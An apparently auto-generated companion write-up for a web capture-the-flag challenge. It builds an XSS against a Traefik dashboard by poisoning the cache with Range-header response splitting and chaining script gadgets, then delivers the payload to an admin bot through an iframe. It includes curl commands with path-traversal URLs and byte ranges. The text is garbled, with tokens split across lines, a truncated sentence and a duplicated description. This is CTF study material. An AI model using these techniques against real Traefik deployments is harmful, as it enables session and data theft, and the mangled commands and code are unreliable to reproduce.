# terjanq / !writeup.md

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C3BDD25309BDBD08`
> Repository: url/gist-github-com-c10ee755b5
> Original path: https://gist.github.com/terjanq/4e7b495d960f78408b045f62ed8e1b1c
> Source: https://gist.github.com/terjanq/4e7b495d960f78408b045f62ed8e1b1c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

The challenge consisted of three components: Traefik v3.4.5 proxy, a Simple Cache plugin for Traefik, and an admin bot that adds a flag to local storage on the challenge domain. The intended solution combined cache poisoning and request splitting to build an arbitrary XSS payload from the available assets.

## Concept

The challenge consisted of three components: Traefik v3.4.5 proxy, a Simple Cache plugin for Traefik, and an admin bot that adds a flag to local storage on the challenge domain. The intended solution combined cache poisoning and request splitting to build an arbitrary XSS payload from the available assets.

## Objective

Reproduce the documented solution for terjanq / !writeup.md and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Response Splitting
- Injecting Scripts
- Constructing a Gadget
- Sending to Admin

## Tools

curl, file

## Phases

### analysis: Response Splitting

The challenge's core idea was to construct an arbitrary XSS from available assets using response splitting and cache poisoning. The gadget chain used was: 1. e=this 2. t=e.name 3. i=t 4. s=2 5. setTimeout(i,t,s) Each gadget was obtained by making a curl request with a Range: bytes=X-Y header:

```bash
curl -H
"
Host: traefik
"

"
http://busytraffic.web.jctf.pro:10001/dashboard/
"
 -H
"
Range: bytes=X-Y
"
```

### exploitation: Injecting Scripts

All scripts are loaded as modules, which complicates the use of e=this. To overcome this, a script that could be injected non-modularly was required. It happens that /assets/Default-qPSf0Yui.js contains a snippet that creates a new script element pointing to /dashboard/traefiklabs-hub-button-app/main-v1.js. This file is large and contains all the necessary gadgets except for setTimeout. The snippet is shown as follows. To inject the script from Default-qPSf0Yui.js, the following command was used

```bash
curl -H
"
Host: traefik
"

"
http://busytraffic.web.jctf.pro:10001/dashboard/assets/Default-qPSf0Yui.js?/../..//assets/api-DHmvWmr7.js
"
 -H
"
Range: bytes=2556-2769
"
```

**Expected:** const
 
o
=
document
.
createElement
(
"script"
)
;
o
.
async
=
!
0
,
o
.
onload
=
(
)
=>
{
this
.
hasHubButtonComponent
=
customElements
.
get
(
"hub-button-app"
)
!==
void
 
0
}
,
o
.
src
=
"traefiklabs-hub-button-app/main-v1.js"
,
document
.
head
.
appendChild
(
o
)
...
#
 i=t

curl -H 
"
Host: traefik
"
 
"
http://busytraffic.web.jctf.pro:10001/dashboard/assets/Default-qPSf0Yui.js/..%2f..%2f/traefiklabs-hub-button-app/main-v1.js
"
 -H 
"
Range: bytes=76147-76149
"

### analysis: Constructing a Gadget

Each file is cached for 20 seconds. To get multiple gadgets from /dashboard/traefiklabs-hub-button-app/main-v1.js, the application had to load multiple files sequentially, in 20+ second intervals. This was achieved by observing how URL fragments change which modules are loaded. For example, http://traefik/dashboard/assets/Default-qPSf0Yui.js/..%2f..%2f/#/udp/a loads index-BH-fqmTU.js and api-DHmvWmr7.js, while #/udp/routers loads more modules. This behavior was chained four times to inject /dash

**Expected:** #
 Execute XSS at http://traefik/dashboard/assets/Default-qPSf0Yui.js/..%2f..%2f/#/

#
 setTimeout(i,t,s)

curl -H 
"
Host: traefik
"
 --path-as-is 
"
http://busytraffic.web.jctf.pro:10001/dashboard/assets/Default-qPSf0Yui.js/..%2f..%2f/assets/Index-C0I-aNet.js
"
 -H 
"
Range: bytes=13217-13233
"

### analysis: Sending to Admin

The final step was to send the exploit to the admin. The page was frameable, so an iframe was created with the XSS payload in its name and pointed to the first URL fragment. The iframe was then redirected to execute the full chain. The attached files provide a more detailed look at the exploit. Raw exploit.html Raw xss-v3.5.0.sh Rendered timeline since 2025-08-06 02:20:35 Sign up for free to join this conversation on GitHub . Already have an account? Sign in to comment /.container

## Source

- Repository: `url/gist-github-com-c10ee755b5`
- Path: `https://gist.github.com/terjanq/4e7b495d960f78408b045f62ed8e1b1c`
- Commit: ``
- URL: https://gist.github.com/terjanq/4e7b495d960f78408b045f62ed8e1b1c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
